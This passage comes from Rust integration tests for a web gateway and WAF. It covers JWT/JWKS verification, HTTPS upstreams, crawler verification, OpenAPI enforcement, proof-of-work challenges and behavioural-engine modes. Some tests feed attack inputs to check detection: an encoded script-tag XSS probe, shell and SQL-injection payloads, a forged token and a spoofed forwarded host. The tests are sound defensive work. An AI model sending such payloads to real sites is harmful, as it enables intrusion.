    let (layer, waf, reasons) = of("198.51.100.90");
    assert!(waf.is_empty() && layer != "waf", "{layer} {waf:?}");
    assert!(
        reasons.contains("waf exclusion: WordPress: post editor"),
        "{reasons}"
    );
    // the same payload elsewhere: blocked by the WAF
    assert_eq!(of("198.51.100.91").0, "waf");
    // another field of the editor's request is still inspected
    let (layer, waf, _) = of("198.51.100.92");
    assert_eq!(layer, "waf");
    assert_eq!(waf, ["sql_injection at body:post_title"]);
    // a traversal doesn't borrow the editor's exclusion
    assert_eq!(of("198.51.100.93").0, "waf");
    // an own rule: shell in a snippet's code passes the WAF (only command injection is
    // excluded: `/etc/passwd` would still be path traversal), SQL injection doesn't
    let (layer, waf, reasons) = of("198.51.100.94");
    assert!(waf.is_empty() && layer != "waf", "{layer} {waf:?}");
    assert!(reasons.contains("waf exclusion: snippets"));
    assert_eq!(of("198.51.100.95").0, "waf");
    let _ = std::fs::remove_dir_all(&dir);
}

// ---- [identity] jwks_url ----

/// An RS256 token for `sub` with `kid`, signed with a PKCS #8 RSA key, valid for an hour.
fn rs256(sub: &str, kid: &str, pk8: &[u8]) -> String {
    use pattern_guard_gateway::identity::jwt::b64url_encode;
    use ring::rand::SystemRandom;
    use ring::signature::{RSA_PKCS1_SHA256, RsaKeyPair};
    let exp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs()
        + 3600;
    let msg = format!(
        "{}.{}",
        b64url_encode(format!(r#"{{"alg":"RS256","typ":"JWT","kid":"{kid}"}}"#).as_bytes()),
        b64url_encode(format!(r#"{{"sub":"{sub}","exp":{exp}}}"#).as_bytes())
    );
    let kp = RsaKeyPair::from_pkcs8(pk8).unwrap();
    let mut sig = vec![0; kp.public().modulus_len()];
    kp.sign(
        &RSA_PKCS1_SHA256,
        &SystemRandom::new(),
        msg.as_bytes(),
        &mut sig,
    )
    .unwrap();
    format!("{msg}.{}", b64url_encode(&sig))
}

#[tokio::test]
async fn identity_keys_come_from_the_providers_jwks_url() {
    // the identity provider: serves the JWKS, counts fetches
    let fetches = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let idp = l.local_addr().unwrap();
    let f2 = fetches.clone();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            let f = f2.clone();
            tokio::spawn(async move {
                let svc = service_fn(move |req: Request<hyper::body::Incoming>| {
                    f.fetch_add(1, Ordering::Relaxed);
                    let ok = req.uri().path() == "/.well-known/jwks.json";
                    async move {
                        let mut r = Response::new(Full::new(Bytes::from(if ok {
                            include_str!("../src/identity/testdata/jwks.json")
                        } else {
                            ""
                        })));
                        if !ok {
                            *r.status_mut() = StatusCode::NOT_FOUND;
                        }
                        Ok::<_, Infallible>(r)
                    }
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .await;
            });
        }
    });
    let up = start_upstream().await;
    let gw = start_gateway_for(
        up,
        &format!(
            "mode = \"detect\"\n[identity]\njwks_url = \"http://{idp}/.well-known/jwks.json\"\n"
        ),
    )
    .await;
    // fetched at start (no key file, no secret)
    let metric = |m: &str, name: &str| -> u64 {
        m.lines()
            .find_map(|l| l.strip_prefix(name)?.trim().parse().ok())
            .unwrap_or(0)
    };
    let mut waited = 0;
    loop {
        let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
        if metric(&m, "pattern_guard_jwks_keys ") == 2 || waited > 50 {
            assert_eq!(metric(&m, "pattern_guard_jwks_keys "), 2, "{m}");
            assert_eq!(
                metric(&m, "pattern_guard_jwks_refreshes_total{result=\"ok\"} "),
                1
            );
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
        waited += 1;
    }
    assert_eq!(fetches.load(Ordering::Relaxed), 1);
    // a token signed with the provider's key verifies; one from an unknown key doesn't
    let good = format!(
        "Bearer {}",
        rs256(
            "alice",
            "rsa-1",
            include_bytes!("../src/identity/testdata/rsa.pk8")
        )
    );
    let forged = format!(
        "Bearer {}",
        rs256(
            "mallory",
            "rotated-2",
            include_bytes!("../src/identity/testdata/rsa2.pk8")
        )
    );
    send(
        gw.addr,
        "GET",
        "/account",
        &[("authorization", good.as_str())],
        "",
    )
    .await;
    send(
        gw.addr,
        "GET",
        "/account",
        &[("authorization", forged.as_str())],
        "",
    )
    .await;
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert_eq!(
        metric(
            &m,
            "pattern_guard_identity_tokens_total{result=\"verified\"} "
        ),
        1,
        "{m}"
    );
    assert_eq!(
        metric(
            &m,
            "pattern_guard_identity_tokens_total{result=\"invalid\"} "
        ),
        1
    );
}

// ---- https:// upstreams ----

/// An HTTPS upstream (the test CA's certificate for localhost / 127.0.0.1) that answers
/// with the HTTP version it was spoken to in.
async fn start_https_upstream() -> SocketAddr {
    use rustls_pki_types::pem::PemObject;
    use rustls_pki_types::{CertificateDer, PrivateKeyDer};
    let certs: Vec<CertificateDer<'static>> =
        CertificateDer::pem_file_iter(format!("{TLS_DIR}/cert.pem"))
            .unwrap()
            .collect::<Result<_, _>>()
            .unwrap();
    let key = PrivateKeyDer::from_pem_file(format!("{TLS_DIR}/key.pem")).unwrap();
    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let mut cfg = rustls::ServerConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(certs, key)
        .unwrap();
    cfg.alpn_protocols = vec![b"h2".to_vec(), b"http/1.1".to_vec()];
    let acceptor = tokio_rustls::TlsAcceptor::from(Arc::new(cfg));
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            let acceptor = acceptor.clone();
            tokio::spawn(async move {
                let Ok(tls) = acceptor.accept(s).await else {
                    return;
                };
                let svc = service_fn(|req: Request<hyper::body::Incoming>| async move {
                    let h = |n: &str| {
                        req.headers()
                            .get(n)
                            .map_or(String::new(), |v| v.to_str().unwrap_or("").to_string())
                    };
                    let body = format!(
                        "{:?} host={} xfh={}",
                        req.version(),
                        h("host"),
                        h("x-forwarded-host")
                    );
                    Ok::<_, Infallible>(Response::new(Full::new(Bytes::from(body))))
                });
                let _ = hyper_util::server::conn::auto::Builder::new(TokioExecutor::new())
                    .serve_connection(TokioIo::new(tls), svc)
                    .await;
            });
        }
    });
    addr
}

#[tokio::test]
async fn https_upstreams_are_verified_and_may_speak_http2() {
    let up = start_https_upstream().await;
    let base = |extra: &str| {
        format!(
            "upstream = \"https://localhost:{}\"\nmode = \"detect\"\npreserve_host = false\n{extra}",
            up.port()
        )
    };
    let ca = format!("upstream_ca_file = \"{TLS_DIR}/ca.pem\"\n");
    // trusted through upstream_ca_file: HTTP/1.1 by default, the upstream's own Host
    let gw = start_gateway_toml(&base(&ca)).await;
    let r = send(gw.addr, "GET", "/hello", &[], "").await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    // the upstream's own Host; the client's in X-Forwarded-Host (a client-sent one replaced)
    assert_eq!(
        r.body,
        format!("HTTP/1.1 host=localhost:{} xfh={}", up.port(), gw.addr)
    );
    let r = send(
        gw.addr,
        "GET",
        "/hello",
        &[("x-forwarded-host", "evil.example")],
        "",
    )
    .await;
    assert!(r.body.ends_with(&format!("xfh={}", gw.addr)), "{}", r.body);
    // upstream_http2: negotiated in TLS
    let gw = start_gateway_toml(&base(&format!("{ca}upstream_http2 = true\n"))).await;
    let r = send(gw.addr, "GET", "/hello", &[], "").await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    assert!(r.body.starts_with("HTTP/2.0"), "{}", r.body);
    // without the CA the certificate isn't trusted: no answer from the upstream
    let gw = start_gateway_toml(&base("")).await;
    let r = send(gw.addr, "GET", "/hello", &[], "").await;
    assert_eq!(r.status, StatusCode::BAD_GATEWAY, "{}", r.body);
    // a CA file that isn't one: the gateway doesn't start
    let bad = GatewayConfig::from_toml_str(&base(&format!(
        "upstream_ca_file = \"{TLS_DIR}/README.md\"\n"
    )))
    .unwrap();
    assert!(pattern_guard_gateway::build_state(bad).is_err());
}

// ---- [verified_bots] ----

#[tokio::test]
async fn verified_crawlers_pass_the_behavioural_engine_and_fake_ones_are_challenged() {
    // the crawler operator's published ranges (plain text)
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let lists = l.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            tokio::spawn(async move {
                let svc = service_fn(|_req: Request<hyper::body::Incoming>| async {
                    Ok::<_, Infallible>(Response::new(Full::new(Bytes::from(
                        "# testbot\n203.0.113.0/24\n",
                    ))))
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .await;
            });
        }
    });
    let up = start_upstream().await;
    let dir = std::env::temp_dir().join(format!("pg_gw_crawlers_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let log = dir.join("decisions.log");
    let _ = std::fs::remove_file(&log);
    let gw = start_gateway_for(
        up,
        &format!(
            "[verified_bots]\nenabled = true\nproviders = []\n[[verified_bots.custom]]\nname = \"testbot\"\nuser_agents = [\"TestBot\"]\nurls = [\"http://{lists}/ranges.txt\"]\n[log]\ndecisions = {log:?}\ninclude_allowed = true\n"
        ),
    )
    .await;
    // wait for the ranges
    for _ in 0..50 {
        let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
        if m.contains("pattern_guard_crawler_lists_total{result=\"ok\"} 1") {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    let bot = "Mozilla/5.0 (compatible; TestBot/1.0; +https://example.com/bot)";
    let browser = "Mozilla/5.0 (X11; Linux x86_64) Chrome/131";
    // a first request that writes to a path scanners probe: the behavioural engine
    // challenges a new client for it
    let probe = |ip: &'static str, ua: &'static str| async move {
        send(
            gw.addr,
            "POST",
            "/wp-admin/post.php",
            &[
                ("x-forwarded-for", ip),
                ("user-agent", ua),
                ("content-type", "application/x-www-form-urlencoded"),
            ],
            "content=hello",
        )
        .await
        .status
    };
    probe("203.0.113.10", bot).await; // the crawler, from its ranges
    probe("198.51.100.10", browser).await; // the same request from a browser (control)
    let fake = probe("198.51.100.11", bot).await; // the crawler's name from elsewhere
    assert_ne!(fake, StatusCode::OK, "a fake crawler is challenged");
    let lines = log_lines(&log, 3).await;
    let of = |ip: &str| {
        let pg = &lines.iter().find(|l| l["src_ip"] == ip).unwrap()["pattern_guard"];
        (
            pg["action"].as_str().unwrap().to_string(),
            pg["layer"].as_str().unwrap().to_string(),
            pg["reasons"].to_string(),
        )
    };
    let (_, layer, _) = of("198.51.100.10");
    assert_eq!(
        layer, "behaviour",
        "the control: the engine challenges this request"
    );
    let (action, layer, reasons) = of("203.0.113.10");
    assert_eq!(action, "allow", "{layer} {reasons}");
    assert!(reasons.contains("verified crawler testbot"), "{reasons}");
    let (action, layer, reasons) = of("198.51.100.11");
    assert_eq!(
        (action.as_str(), layer.as_str()),
        ("challenge", "crawler"),
        "{reasons}"
    );
    assert!(reasons.contains("crawler:testbot claimed from outside its published ranges"));
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_crawlers_total{result=\"verified\"} 1"),
        "{m}"
    );
    assert!(m.contains("pattern_guard_crawlers_total{result=\"fake\"} 1"));
    let _ = std::fs::remove_dir_all(&dir);
}

// ---- [api] enforce ----

#[tokio::test]
async fn api_enforce_answers_what_the_spec_does_not_allow_with_400() {
    let dir = test_dir("api_enforce");
    let spec = dir.join("openapi.json");
    std::fs::write(
        &spec,
        r#"{"openapi":"3.0.3","info":{"title":"shop","version":"1"},"paths":{
          "/api/items/{id}":{"get":{"parameters":[
            {"name":"id","in":"path","required":true,"schema":{"type":"integer"}},
            {"name":"page","in":"query","schema":{"type":"integer"}}]}},
          "/api/items":{"post":{"requestBody":{"content":{"application/json":{"schema":{"type":"object","properties":{
            "name":{"type":"string"},"price":{"type":"number"}}}}}}}}}}"#,
    )
    .unwrap();
    let up = start_upstream().await;
    let cfg = |mode: &str| {
        format!(
            "[api]\nspec = {:?}\nenforce = \"{mode}\"\nenforce_paths = [\"/api/\"]\n",
            spec.display().to_string()
        )
    };
    let gw = start_gateway_for(up, &cfg("block")).await;
    let json = [
        ("content-type", "application/json"),
        ("x-forwarded-for", "198.51.100.130"),
    ];
    let get = |path: &'static str| async move {
        send(
            gw.addr,
            "GET",
            path,
            &[("x-forwarded-for", "198.51.100.131")],
            "",
        )
        .await
    };
    assert_eq!(get("/api/items/7?page=2").await.status, StatusCode::OK);
    let r = get("/api/items/7?debug=1").await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST);
    assert_eq!(
        get("/api/items/abc").await.status,
        StatusCode::BAD_REQUEST,
        "a typed path parameter"
    );
    assert_eq!(
        get("/api/admin/users").await.status,
        StatusCode::BAD_REQUEST,
        "an undocumented route"
    );
    assert_eq!(
        get("/index.html").await.status,
        StatusCode::OK,
        "outside enforce_paths"
    );
    let r = send(
        gw.addr,
        "DELETE",
        "/api/items/7",
        &[("x-forwarded-for", "198.51.100.132")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST, "an undocumented method");
    let r = send(
        gw.addr,
        "POST",
        "/api/items",
        &json,
        r#"{"name":"lamp","price":20}"#,
    )
    .await;
    assert_eq!(r.status, StatusCode::OK);
    let r = send(
        gw.addr,
        "POST",
        "/api/items",
        &json,
        r#"{"name":"lamp","price":20,"isAdmin":true}"#,
    )
    .await;
    assert_eq!(
        r.status,
        StatusCode::BAD_REQUEST,
        "mass assignment: an undeclared field"
    );
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_api_violations_total{kind=\"undocumented\"} 3"),
        "{m}"
    );
    assert!(m.contains("pattern_guard_api_violations_total{kind=\"undeclared\"} 2"));
    assert!(m.contains("pattern_guard_blocked_total{layer=\"api\"} 5"));
    // log mode: noted, not refused
    let gw = start_gateway_for(up, &cfg("log")).await;
    let r = send(
        gw.addr,
        "GET",
        "/api/admin/users",
        &[("x-forwarded-for", "198.51.100.133")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK);
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_api_violations_total{kind=\"undocumented\"} 1"),
        "{m}"
    );
    // a spec is needed, and the paths it covers
    assert!(
        GatewayConfig::from_toml_str(
            "upstream = \"http://x\"\n[api]\nenforce = \"block\"\nenforce_paths = [\"/api/\"]\n"
        )
        .is_err()
    );
    assert!(
        GatewayConfig::from_toml_str(&format!(
            "upstream = \"http://x\"\n[api]\nspec = {:?}\nenforce = \"block\"\n",
            spec.display().to_string()
        ))
        .is_err()
    );
}

// ---- [challenge] reject_automation ----

#[tokio::test]
async fn automated_browsers_fail_the_challenge() {
    for (extra, accepted_with_webdriver) in [
        ("", false),
        ("[challenge]\nreject_automation = false\n", true),
    ] {
        // start_gateway_for sets [challenge] difficulty; a second [challenge] table would
        // clash, so the key goes through the state's config instead
        let gw = if extra.is_empty() {
            start_gateway("").await
        } else {
            let up = start_upstream().await;
            let toml = format!(
                "upstream = \"http://{up}\"\n[client_ip]\ntrusted_proxies = [\"127.0.0.1\"]\n{extra}difficulty = 8\n"
            );
            start_gateway_toml(&toml).await
        };
        gw.state.learned.intel.add(
            Cidr::parse("192.0.2.61").unwrap(),
            IntelEntry {
                action: IntelAction::Challenge,
                source: "test".into(),
                reason: "suspicious".into(),
                expires: None,
            },
        );
        let xff = ("x-forwarded-for", "192.0.2.61");
        let page = send(gw.addr, "GET", "/shop", &[xff, ("accept", "text/html")], "").await;
        assert!(
            page.body.contains("navigator.webdriver"),
            "the page reports it"
        );
        let vars = &page.body[page.body.find("var N=").unwrap()..];
        let nonce = between(vars, "var N=\"", "\"");
        let e = between(vars, ",E=", ",");
        let d: u32 = between(vars, ",D=", ",").parse().unwrap();
        let s = between(vars, ",S=\"", "\"");
        let counter = (0u64..)
            .find(|c| {
                let h = Sha256::digest(format!("{nonce}:{c}").as_bytes());
                pattern_guard_gateway::challenge::leading_zero_bits(&h) >= d
            })
            .unwrap();
        let verify = |w: &str| {
            format!(
                "/.pattern-guard/verify?n={nonce}&e={e}&d={d}&s={s}&c={counter}&w={w}&r=%2Fshop"
            )
        };
        // a valid solution from a browser that says it is automated
        let r = send(gw.addr, "GET", &verify("1"), &[xff], "").await;
        if accepted_with_webdriver {
            assert_eq!(r.status, StatusCode::FOUND, "reject_automation = false");
        } else {
            assert_eq!(r.status, StatusCode::FORBIDDEN);
            assert!(r.headers.get("set-cookie").is_none());
            let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
            assert!(
                m.contains("pattern_guard_challenges_automation_total 1"),
                "{m}"
            );
            // the same solution without it passes
            let r = send(gw.addr, "GET", &verify("0"), &[xff], "").await;
            assert_eq!(r.status, StatusCode::FOUND);
        }
    }
}

#[tokio::test]
async fn waf_detection_paranoia_notes_what_a_higher_level_would_block() {
    let dir = test_dir("detection_paranoia");
    let log = dir.join("decisions.log");
    let gw = start_gateway(&format!(
        "mode = \"prevent\"\n[waf]\nparanoia = 1\ndetection_paranoia = 2\n[log]\ndecisions = {log:?}\ninclude_allowed = true\n"
    ))
    .await;
    // `$a(1)`: only paranoia 2 blocks it; a clean request: neither
    let r = send(
        gw.addr,
        "GET",
        "/p?x=%24a%281%29",
        &[("x-forwarded-for", "198.51.100.140")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "blocking stays at paranoia 1");
    send(
        gw.addr,
        "GET",
        "/p?x=hello",
        &[("x-forwarded-for", "198.51.100.141")],
        "",
    )
    .await;
    let lines = log_lines(&log, 2).await;
    let reasons = |ip: &str| {
        lines.iter().find(|l| l["src_ip"] == ip).unwrap()["pattern_guard"]["reasons"].to_string()
    };
    let r = reasons("198.51.100.140");
    assert!(
        r.contains("waf at paranoia 2 would block") && r.contains("query:x"),
        "{r}"
    );
    assert!(!reasons("198.51.100.141").contains("would block"));
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_waf_detection_only_total 1"),
        "{m}"
    );
    // below paranoia: refused
    assert!(
        GatewayConfig::from_toml_str(
            "upstream = \"http://x\"\n[waf]\nparanoia = 2\ndetection_paranoia = 1\n"
        )
        .is_err()
    );
}

/// A gateway whose behavioural engine is unsure of every request, whatever its model:
/// `mode = "rules"` with no rule leaves the risk at 0 without the model, and the bands
/// put 0 in the challenge band (`delay_below = 0`, `challenge_below = 1`). The engine's
/// delay is 0.3 s. `POST /webhooks/` is a server route, `/app/v<n>/` an app route.
async fn unsure_gateway(
    name: &str,
    challenge: bool,
    extra: &str,
) -> (Gw, std::path::PathBuf, std::path::PathBuf) {
    let dir = std::env::temp_dir().join(format!("pg_gw_unsure_{name}_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let guard = dir.join("guard.toml");
    std::fs::write(
        &guard,
        "[guard]\nmode = \"rules\"\nallow_below = 0.0\nwarn_below = 0.0\ndelay_below = 0.0\nchallenge_below = 1.0\ndelay_secs = 0.3\n",
    )
    .unwrap();
    let log = dir.join("decisions.jsonl");
    let _ = std::fs::remove_file(&log);
    let up = start_upstream().await;
    let toml = format!(
        "upstream = \"http://{up}\"\nmode = \"prevent\"\nguard_config = {:?}\ndelay_max_secs = 3.0\n{extra}\n\
         [challenge]\nenabled = {challenge}\ndifficulty = 8\n\
         [clients]\n\
         [[clients.routes]]\npath = \"/webhooks/\"\nmethods = [\"POST\"]\nkind = \"server\"\n\
         [[clients.routes]]\npath_regex = \"^/app/v[0-9]+/\"\nkind = \"app\"\n\
         [log]\ndecisions = {:?}\n",
        guard.display().to_string(),
        log.display().to_string(),
    );
    (start_gateway_toml(&toml).await, log, dir)
}

/// The decision-log line of `url`.
fn line_of<'a>(lines: &'a [serde_json::Value], url: &str) -> &'a serde_json::Value {
    (lines.iter())
        .find(|l| l["http"]["url"] == url)
        .unwrap_or_else(|| panic!("no line for {url}"))
}

/// Live finding A-3: with the challenge off, an unsure engine used to block a supplier's
/// webhook and a mobile app. On their routes it is now forwarded and logged.
#[tokio::test]
async fn an_unsure_engine_forwards_server_and_app_routes_even_with_the_challenge_off() {
    let rule =
        "[[rules]]\nname = \"hook check\"\npath = \"/webhooks/ops\"\naction = \"challenge\"\n";
    let (gw, log, dir) = unsure_gateway("server", false, rule).await;
    let json = [("content-type", "application/json")];
    let r = send(gw.addr, "POST", "/webhooks/pay", &json, r#"{"amount":1}"#).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    assert!(
        r.body.starts_with("upstream POST /webhooks/pay"),
        "{}",
        r.body
    );
    let r = send(gw.addr, "GET", "/app/v2/feed", &[], "").await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    // an operator's challenge on a server route is unchanged: a block with the challenge off
    let r = send(gw.addr, "POST", "/webhooks/ops", &json, "{}").await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);

    let lines = log_lines(&log, 3).await;
    let hook = line_of(&lines, "/webhooks/pay");
    let pg = &hook["pattern_guard"];
    assert_eq!(pg["action"], "allow", "{hook}");
    assert_eq!(pg["layer"], "behaviour", "{hook}");
    assert_eq!(pg["enforced"], true, "{hook}");
    assert_eq!(hook["http"]["status"], 200, "{hook}");
    let reasons = pg["reasons"].to_string();
    assert!(
        reasons.contains("ml:") && reasons.contains("unsure:not-challenged (server route)"),
        "{reasons}"
    );
    let app = line_of(&lines, "/app/v2/feed")["pattern_guard"]["reasons"].to_string();
    assert!(app.contains("unsure:not-challenged (app route)"), "{app}");
    let ops = &line_of(&lines, "/webhooks/ops")["pattern_guard"];
    assert_eq!(ops["action"], "block", "{ops}");
    assert_eq!(ops["layer"], "rule", "{ops}");

    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_requests_total{action=\"warn\"} 2"),
        "{m}"
    );
    assert!(
        m.contains("pattern_guard_requests_total{action=\"block\"} 1"),
        "{m}"
    );
    let _ = std::fs::remove_dir_all(&dir);
}

/// On a browser route an unsure engine is challenged when the challenge is on, and
/// delayed (by its own delay, not `delay_max_secs`) when it is off: never blocked.
#[tokio::test]
async fn an_unsure_engine_delays_a_browser_route_with_the_challenge_off_and_challenges_it_on() {
    let html = [("accept", "text/html")];
    let (gw, log, dir) = unsure_gateway("browser_off", false, "").await;
    let started = std::time::Instant::now();
    let r = send(gw.addr, "GET", "/shop", &html, "").await;
    let took = started.elapsed();
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    assert!(r.body.starts_with("upstream GET /shop"), "{}", r.body);
    assert!(
        took >= Duration::from_millis(250) && took < Duration::from_millis(2500),
        "the engine's 0.3 s: {took:?}"
    );
    // no encoding moves a request onto the server route, nor another method
    let r = send(gw.addr, "POST", "/%77ebhooks/pay", &[], "").await;
    assert_eq!(r.status, StatusCode::OK);
    let r = send(gw.addr, "GET", "/webhooks/pay", &[], "").await;
    assert_eq!(r.status, StatusCode::OK);
    let lines = log_lines(&log, 3).await;
    for url in ["/shop", "/%77ebhooks/pay", "/webhooks/pay"] {
        let pg = &line_of(&lines, url)["pattern_guard"];
        assert_eq!(pg["action"], "delay", "{url}: {pg}");
        assert_eq!(pg["layer"], "behaviour", "{url}: {pg}");
        let reasons = pg["reasons"].to_string();
        assert!(
            reasons.contains("unsure:delayed (challenge disabled)"),
            "{reasons}"
        );
    }
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_requests_total{action=\"delay\"} 3"),
        "{m}"
    );
    assert!(
        m.contains("pattern_guard_requests_total{action=\"block\"} 0"),
        "{m}"
    );
    let _ = std::fs::remove_dir_all(&dir);

    // the same requests with the challenge on: the browser route is challenged as before,
    // the server route still isn't
    let (gw, log, dir) = unsure_gateway("browser_on", true, "").await;
    let r = send(gw.addr, "GET", "/shop", &html, "").await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    assert!(
        r.body.contains("var N=\""),
        "the proof-of-work page: {}",
        r.body
    );
    let r = send(gw.addr, "GET", "/shop?api=1", &[], "").await;
    assert!(r.body.contains("challenge_required"), "{}", r.body);
    let r = send(gw.addr, "POST", "/webhooks/pay", &[], "").await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    let lines = log_lines(&log, 3).await;
    let pg = &line_of(&lines, "/shop")["pattern_guard"];
    assert_eq!(pg["action"], "challenge", "{pg}");
    assert!(!pg["reasons"].to_string().contains("unsure:"), "{pg}");
    let pg = &line_of(&lines, "/webhooks/pay")["pattern_guard"];
    assert_eq!(pg["action"], "allow", "{pg}");
    assert!(
        (pg["reasons"].to_string()).contains("unsure:not-challenged (server route)"),
        "{pg}"
    );
    let _ = std::fs::remove_dir_all(&dir);
}

/// Live finding A-1, with the built-in model: a supplier's webhook is a write from a
/// client that never reads first. On a route declared `server` the engine doesn't count
/// that; on any other route the same first request is delayed for it.
#[tokio::test]
async fn a_first_write_on_a_server_route_is_not_held_against_the_caller() {
    // one fresh gateway per request: each is its caller's first contact
    async fn first_post(name: &str, path: &str) -> serde_json::Value {
        let dir = std::env::temp_dir().join(format!("pg_gw_{name}_{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let log = dir.join("decisions.jsonl");
        let _ = std::fs::remove_file(&log);
        let up = start_upstream().await;
        let toml = format!(
            "upstream = \"http://{up}\"\nmode = \"prevent\"\ndelay_max_secs = 0.2\n\
             [challenge]\nenabled = false\n\
             [clients]\n\
             [[clients.routes]]\npath = \"/webhooks/\"\nmethods = [\"POST\"]\nkind = \"server\"\n\
             [log]\ndecisions = {:?}\ninclude_allowed = true\n",
            log.display().to_string(),
        );
        let gw = start_gateway_toml(&toml).await;
        let h = [
            ("content-type", "application/json"),
            ("user-agent", "okhttp/4.9.1"),
        ];
        let r = send(gw.addr, "POST", path, &h, "{}").await;
        assert_eq!(r.status, StatusCode::OK, "{}", r.body);
        let lines = log_lines(&log, 1).await;
        let line = line_of(&lines, path)["pattern_guard"].clone();
        let _ = std::fs::remove_dir_all(&dir);
        line
    }
    let hook = first_post("server_route", "/webhooks/supplier/events").await;
    assert_eq!(hook["action"], "allow", "{hook}");
    assert!(
        !hook["reasons"].to_string().contains("cold_write"),
        "{hook}"
    );
    assert!(hook["risk"].as_f64().unwrap() < 0.3, "{hook}");
    // the same request on a route nobody declared
    let other = first_post("undeclared_route", "/orders/callback/events").await;
    assert_eq!(other["action"], "delay", "{other}");
    assert!(
        other["reasons"].to_string().contains("cold_write"),
        "{other}"
    );
}

// ---- `detect_layers`: prevent mode with some layers only watching ----

/// A prevent-mode gateway whose `layers` only watch (`detect_layers`), with `extra`
/// sections. Its behavioural engine decides the same for every request: `mode = "rules"`
/// with no rule leaves the risk at 0, and `bands` (risk bands) place 0 where the test
/// needs it; none allows it. Repeat offenders are banned after 3 blocks within 60 s.
async fn watching_gateway(
    name: &str,
    layers: &str,
    bands: &str,
    extra: &str,
) -> (Gw, std::path::PathBuf, std::path::PathBuf) {
    let dir = std::env::temp_dir().join(format!("pg_gw_watch_{name}_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let guard = dir.join("guard.toml");
    std::fs::write(&guard, format!("[guard]\nmode = \"rules\"\n{bands}")).unwrap();
    let log = dir.join("decisions.jsonl");
    let _ = std::fs::remove_file(&log);
    let up = start_upstream().await;
    let toml = format!(
        "upstream = \"http://{up}\"\nmode = \"prevent\"\ndetect_layers = [{layers}]\n\
         guard_config = {:?}\ndelay_max_secs = 0.2\n{extra}\n\
         [bans]\nthreshold = 3\nwindow_secs = 60\nban_secs = 300\n\
         [client_ip]\ntrusted_proxies = [\"127.0.0.1\"]\n\
         [log]\ndecisions = {:?}\n",
        guard.display().to_string(),
        log.display().to_string(),
    );
    (start_gateway_toml(&toml).await, log, dir)
}

/// `name`'s value in the Prometheus text `m`.
fn metric_value(m: &str, name: &str) -> u64 {
    (m.lines())
        .find_map(|l| l.strip_prefix(name)?.strip_prefix(' '))
        .and_then(|v| v.trim().parse().ok())
        .unwrap_or_else(|| panic!("{name} missing: {m}"))
}

fn reasons_of(line: &serde_json::Value) -> Vec<String> {
    (line["pattern_guard"]["reasons"].as_array().unwrap().iter())
        .map(|r| r.as_str().unwrap().to_string())
        .collect()
}

/// Live findings A-1 to A-3: the behavioural engine must not be enforced on the first
/// deployment while its WAF can be. With `behaviour` watched, an attack is refused by the
/// WAF, and what only the engine would stop is forwarded, logged as detect mode logs it,
/// and bans no one.
#[tokio::test]
async fn detect_layers_behaviour_enforces_the_waf_and_only_watches_the_engine() {
    // an engine that would block every request
    let bands = "allow_below = 0.0\nwarn_below = 0.0\ndelay_below = 0.0\n";
    let (gw, log, dir) = watching_gateway("behaviour", "\"behaviour\"", bands, "").await;
    let visitor = ("x-forwarded-for", "203.0.113.80");
    for _ in 0..3 {
        let r = send(gw.addr, "GET", "/shop", &[visitor], "").await;
        assert_eq!(r.status, StatusCode::OK, "{}", r.body);
        assert!(r.body.starts_with("upstream GET /shop"), "{}", r.body);
    }
    let attacker = ("x-forwarded-for", "203.0.113.81");
    let xss = "/s?q=%3Cscript%3Ealert(1)%3C/script%3E";
    let r = send(gw.addr, "GET", xss, &[attacker], "").await;
    assert_eq!(r.status, StatusCode::FORBIDDEN, "{}", r.body);

    let lines = log_lines(&log, 4).await;
    let shop: Vec<&serde_json::Value> = (lines.iter())
        .filter(|l| l["http"]["url"] == "/shop")
        .collect();
    assert_eq!(shop.len(), 3, "{lines:?}");
    for l in &shop {
        let pg = &l["pattern_guard"];
